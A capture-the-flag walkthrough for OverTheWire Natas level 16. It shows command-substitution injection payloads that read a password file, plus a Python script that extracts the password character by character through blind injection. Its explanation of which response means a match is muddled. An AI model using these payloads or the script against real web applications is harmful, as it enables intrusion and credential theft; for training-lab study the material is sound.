**Level info**
**URL** : http://natas16.natas.labs.overthewire.org/
**username** : natas16
**password** : hPkjKYviLQctEW33QmuXL6eDVfMW4sGo

**Previous level** : [[Natas 15 → 16 Walkthrough]]

After logging in, the main page should look like this:

![[natas16 main.png]]

So we see `For security reasons, we now filter even more on certain characters` to confirm that we check at the source code :

```php
<?php

$key = "";

if(array_key_exists("needle", $_REQUEST)) {
	$key = $_REQUEST["needle"];
}

if($key != "") {
	if(preg_match('/[;|&`\'"]/',$key)) {
		print "Input contains an illegal character!";
	} else {
		passthru("grep -i \"$key\" dictionary.txt");
	}
}

?>
```

So we notice that the code actually filters some characters but not all. We see that `$` and `()` are not filtered so we might be able to use the [Command Substitution](https://www.gnu.org/software/bash/manual/html_node/Command-Substitution.html) method.

Our first attempt is :

```bash
$(cat /etc/natas_webpass/natas17)
```

We get nothing returned.

![[natas16 grep a.png]]

So we try to see if the code contains any letters by using [grep](https://man7.org/linux/man-pages/man1/grep.1.html) , just like so :

```bash
$(grep a /etc/natas_webpass/natas17)
```

We get the whole `alphabet.txt` in return. 

![[natas16 alphabel.txt.png]]

We try the same command again but this time i changed `a` to `b` :

```bash
$(grep b /etc/natas_webpass/natas17)
```

We get nothing again.

![[natas16 grep b.png]]

This indicates that our first injected command, searching for the letter `a` in `/etc/natas_webpass/natas17` was incorrect/false and that the second one with `b` is correct/true because we don't get the `alphabet.txt` in return. 

So what actually happens is that the [grep](https://man7.org/linux/man-pages/man1/grep.1.html) command checks the password file and if the file contains the character we used [grep](https://man7.org/linux/man-pages/man1/grep.1.html) for it returns a blank page if the character does't exist in the file it returns the `alphabet.txt`.

To not waste our time trying all the letters (both capitalized and lowercase) and also the digits with this simple command, just to find the characters contained in the password and the waste even more time [brute forcing](https://en.wikipedia.org/wiki/Brute-force_attack) the password with hundreds of inputs we are going to try making a [pyhton](https://en.wikipedia.org/wiki/Python_(programming_language)) script to save us our sanity.

The script i wrote looks like this :

```python
import requests
import string

user = 'natas16'
password = 'hPkjKYviLQctEW33QmuXL6eDVfMW4sGo' #change the password inside the brackets to your one
url = 'http://natas16.natas.labs.overthewire.org'

valid_chars = ""
password_guess = ""
characters = string.ascii_letters + string.digits  # a-z, A-Z, 0-9

session = requests.Session()
session.auth = (user, password)

# Step 1: Identifies valid characters in the password
for char in characters:
    if "something" not in session.post(url, data={'needle': f'$(grep {char} /etc/natas_webpass/natas17)something'}).text:
        valid_chars += char

# Step 2: Brute-forces password one character at a time
for _ in range(32):  # Password length is 32 just like all the previous levels
    for char in valid_chars:
        if "something" not in session.post(url, data={'needle': f'$(grep ^{password_guess + char} /etc/natas_webpass/natas17)something'}).text:
            password_guess += char
            break

print("Password:", password_guess)
```

> [!NOTE] Note
> 
>Feel free to use it because its going to work regardless of player/device. Just change the password value to the one you have. 

After running the script in a [code editor](https://en.wikipedia.org/wiki/Source-code_editor) (I personally use [Visual Studio Code](https://code.visualstudio.com/)) we get the following result :


![[natas16 final.png]]

And there you have it.  Enjoy the next level.